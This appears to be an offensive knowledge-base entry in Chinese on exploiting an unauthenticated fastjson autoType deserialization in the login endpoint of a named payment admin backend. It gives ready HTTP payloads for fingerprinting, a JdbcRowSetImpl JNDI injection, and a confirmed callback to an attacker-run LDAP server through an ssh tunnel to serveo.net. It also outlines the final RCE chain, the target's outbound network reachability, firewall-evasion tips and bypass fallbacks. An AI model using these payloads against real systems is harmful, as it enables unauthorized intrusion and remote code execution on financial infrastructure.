# HENGXINPAY 支付管理后台 /paymentadmin/login 未授权 fastjson autoType 反序列化（JNDI 注入/RCE 面）

## 适用面 / 前提

- 载体：任何用 `com.alibaba.fastjson.FastJsonHttpMessageConverter` 解析 `@RequestBody` 的 Spring 接口。实证入口 = HENGXINPAY/恒信付类支付管理后台（自研 Java，包名 `com.bosmatic.web.base`）的登录接口 `POST /paymentadmin/login`。
- **完全未授权**：JSON 解析发生在登录业务逻辑之前，无需任何账号/Cookie/Token；登录失败只是业务层 `errorCode -3/-4`，不影响反序列化。
- 攻击方需要一台目标 JVM 能回连的公网 LDAP/RMI 服务。中继方案（实测可行）：`ssh -R 0:127.0.0.1:1389 serveo.net` 由 serveo 分配 `serveo.net:<port>` 公网入口，本方多协议 LDAP/HTTP 服务器挂本地 1389。
- fastjson 具体版本未探测出；行为等价于 **autoType 全开（任意类实例化，非白名单拒绝态）**。

## 复现四步判据链（指纹 → autoType → JNDI 触发 → 回连实证）

### ① 解析器指纹：fastjson 而非 Jackson

请求（单引号/尾逗号是 fastjson 宽松解析的指纹）：

```
POST /paymentadmin/login HTTP/1.1
Host: <目标域名>
Content-Type: application/json

{'userName':'admin','password':'x'}
```

- 预期：HTTP 200，`{"status":0,"data":{"errorCode":-3}}`——单引号被接受且无解析报错（严格 Jackson 会直接 400）。`{"userName":"admin","password":"x",}`（尾逗号）同样 200。
- 加码：发畸形 `{{{{` → `status:-200`，msg 回显 `com.alibaba.fastjson.JSONException: syntax error`，堆栈直接出现 `FastJsonHttpMessageConverter.readInternal` / `JSONObjectDeserializer.deserialze` → 解析器身份实锤。

### ② autoType 放行判据

```
POST /paymentadmin/login
Content-Type: application/json

{"@type":"java.util.HashMap","userName":"admin","password":"x"}
```

- 预期：HTTP 200 `status:-200`，msg 含 `com.alibaba.fastjson.JSONException: java.util.HashMap cannot be cast to com.alibaba.fastjson.JSONObject`——@type 指定的类被**真实实例化**（若 autoType 关闭应报 `autoType is not support`）。
- 辅助判据：`{"@type":"java.lang.Runtime"}` → `tried to access method java.lang.Runtime.<init>()V from class Fastjson_ASM_Runtime_237`（ASM 代理生成 = 实例化已发生）；应用自有类 `com.bosmatic.web.base.controller.FileUploadController` 亦被实例化。

### ③ JNDI 注入触发（JdbcRowSetImpl + setAutoCommit）

```
POST /paymentadmin/login
Content-Type: application/json

{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://127.0.0.1:9/x","autoCommit":true}
```

- 预期：HTTP 200 `status:-200`，msg 含 `set property error, autoCommit` → `InvocationTargetException` → `java.sql.SQLException: JdbcRowSet (connect) JNDI unable to connect`，堆栈含：
  - `com.sun.rowset.JdbcRowSetImpl.connect(JdbcRowSetImpl.java:634)`
  - ← `setAutoCommit(4067)`
  - ← `Fastjson_ASM_JdbcRowSetImpl_93.deserialze`
  - ← `JSON.parseObject(JSON.java:294)`
  - ← `FastJsonHttpMessageConverter.readInternal(FastJsonHttpMessageConverter.java:73)`
- 含义：JdbcRowSetImpl 已被自动实例化，且 setAutoCommit 触发了**真实 JNDI lookup**——把 dataSourceName 换成攻击者可控的 `ldap://` 即完成 JNDI 注入。

### ④ 出网回连实证（LDAP Bind + Search）

```
POST /paymentadmin/login
Content-Type: application/json

{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://serveo.net:54178/Exploit","autoCommit":true}
```

- 预期：本方 LDAP 服务器日志实收 `LDAP-CONN` + `LDAP-OP 0x60 msgid 1`（Bind）+ `LDAP-OP 0x63 msgid 2`（Search）——目标 JVM 已真实连入我方 LDAP，未授权反序列化 → JNDI → 攻击者服务器链路全部打通。
- 实测记录：serveo.net:54178 中继（`ssh -R 0:127.0.0.1:1389 serveo.net`），本方服务器日志 2026-11-12 02:34:10 实录上述三条。

## RCE 最后一发（未及复验，仅差此步）

对 ④ 的 Search 请求回一个恶意 JNDI Reference（Tomcat `BeanFactory` + `javax.el.ELProcessor` 链；同站指纹 Tomcat 8.5 / JDK 8，classpath 大概率有 el-api）即构成 RCE 交付。本次该恶意 Reference 响应服务器自身有解析 bug（已修复），未及复验最后一发——**JNDI 回连本身已实证，RCE 判定为"仅差最后一发"，未宣称已 getshell**。

## 目标出网矩阵（本次实测，供回连端口/IP 选择）

- 境外 IP **任意高位端口** TCP 可达（不必挤 443）。
- `1.1.1.1` / `8.8.8.8:443` 被 GFW 定点丢弃——别拿知名 anycast IP 测连通性，会误判为"不出网"。
- RFC1918 内网段黑洞（10/172.16-31/192.168 回连探测全浪费）。

## 失败时的常见原因

1. 返回 `autoType is not support` → 目标 fastjson ≥1.2.25 且 autoType 关闭，本打法不通，转 lookalike 类 / expectClass 绕过链。
2. 步骤① 就 400 → 解析器是严格 Jackson，不是 fastjson，止损（参见库内 XXPay/博彩站群的 Jackson 证否条目）。
3. 步骤③ 报 JNDI unable to connect 但本方 LDAP 无连接 → 查出网矩阵：换境外高位端口、避开 GFW 定点丢弃的知名 IP；内网段黑洞别试。
4. LDAP 收到 Bind/Search 但命令没执行 → 问题在恶意 Reference 响应本身（Codebase/ObjectFactory 格式、BeanFactory+EL 依赖是否在目标 classpath、JDK 高版本 trustURLCodebase 限制），与反序列化入口无关。
5. 回连疑似被拦 → dataSourceName 可换 `rmi://`、LDAP 换端口 / LDAPS 等变体。

## 同站姊妹条目（知识库）

- `paymentadmin-file-get-unauth-spring-stacktrace-leak-upload-w`（/paymentadmin/file/get 未鉴权 + 堆栈回显）
- `paymentadmin-login-errorcode-username-enum-no-lockout`（登录错误码差分枚举，-3 不存在 / -4 口令错）